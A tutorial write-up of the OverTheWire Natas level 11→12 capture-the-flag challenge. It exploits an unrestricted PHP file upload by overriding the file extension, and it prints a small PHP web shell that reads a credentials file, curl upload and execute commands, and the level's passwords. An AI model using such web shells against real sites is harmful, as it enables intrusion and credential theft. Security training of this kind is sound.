---
title: "OverTheWire Natas — Level 11 → 12"
description: "A step by step tutorial for OverTheWire Natas Level 11 → 12."
pubDate: "2024-03-02"
slug: "overTheWire-Natas-Level-11-to-12"
category: "Web"
series: "natas"
seriesOrder: 12
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "file-upload"]
officialUrl: "https://overthewire.org/wargames/natas/natas12.html"
comments: true
readingTime: 2
---

## Login

URL: [http://natas12.natas.labs.overthewire.org](http://natas12.natas.labs.overthewire.org)  
Credentials: **natas12:yZdkjAYZRd3R7tq7T5kXMjMJlOIkzDeB**

```bash
# Using curl (optional):
curl -u natas12:yZdkjAYZRd3R7tq7T5kXMjMJlOIkzDeB http://natas12.natas.labs.overthewire.org/
````

![homepage](/assets/images/natas/level-11-to-12/homepage.jpg)

## Task

This challenge introduces a **file upload form**. The goal is to abuse it by uploading a PHP payload that reads the password for the next level.

## A little bit of Theory

The PHP backend uses a hidden `filename` field to generate the uploaded file path:

```php
function makeRandomPathFromFilename($dir, $fn) {
  $ext = pathinfo($fn, PATHINFO_EXTENSION);
  return makeRandomPath($dir, $ext);
}

if (array_key_exists("filename", $_POST)) {
  $target_path = makeRandomPathFromFilename("upload", $_POST["filename"]);
  if (filesize($_FILES['uploadedfile']['tmp_name']) > 1000) {
    echo "File is too big";
  } else {
    if (move_uploaded_file($_FILES['uploadedfile']['tmp_name'], $target_path)) {
      echo "The file <a href=\"$target_path\">$target_path</a> has been uploaded";
    }
  }
}
```

Observations:

* The extension is **fully controlled by the client**.
* There is no MIME validation, only a **1000-byte size limit**.
* By changing the hidden field to `.php`, our file executes on the server.

## Solution

1. **Create a simple PHP shell**

   ```php
   <?php
   echo system("cat /etc/natas_webpass/natas13");
   ?>
   ```

   Save this as `shell.php`.

2. **Upload the file using curl**

   ```bash
   curl -s -L -u natas12:yZdkjAYZRd3R7tq7T5kXMjMJlOIkzDeB 
     -F "MAX_FILE_SIZE=1000" 
     -F "filename=shell.php" 
     -F "uploadedfile=@shell.php" 
     http://natas12.natas.labs.overthewire.org/index.php
   ```

   The server confirms and returns a random upload path such as:

   ```
   upload/h9wdju6piw.php
   ```

3. **Execute the uploaded file**

   Visit the link, or with curl:

   ```bash
   curl -u natas12:yZdkjAYZRd3R7tq7T5kXMjMJlOIkzDeB 
     http://natas12.natas.labs.overthewire.org/upload/h9wdju6piw.php
   ```

   The script runs and prints the password for the next level.

## Password

```
trbs5pCjCrkuSknBBKHhaBxq6Wm1j3LC
```

**Troubleshooting**

* File too big? → Keep your shell minimal (under 1000 bytes).
* Uploaded as `.jpg`? → Ensure you override the hidden `filename` to `.php`.
* 404 on path? → Always use the exact random path shown in the server’s response.

---

**Awesome 🎉** You exploited a file upload vulnerability by controlling the extension, executed your own PHP, and stole the next password. On to **natas13**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)


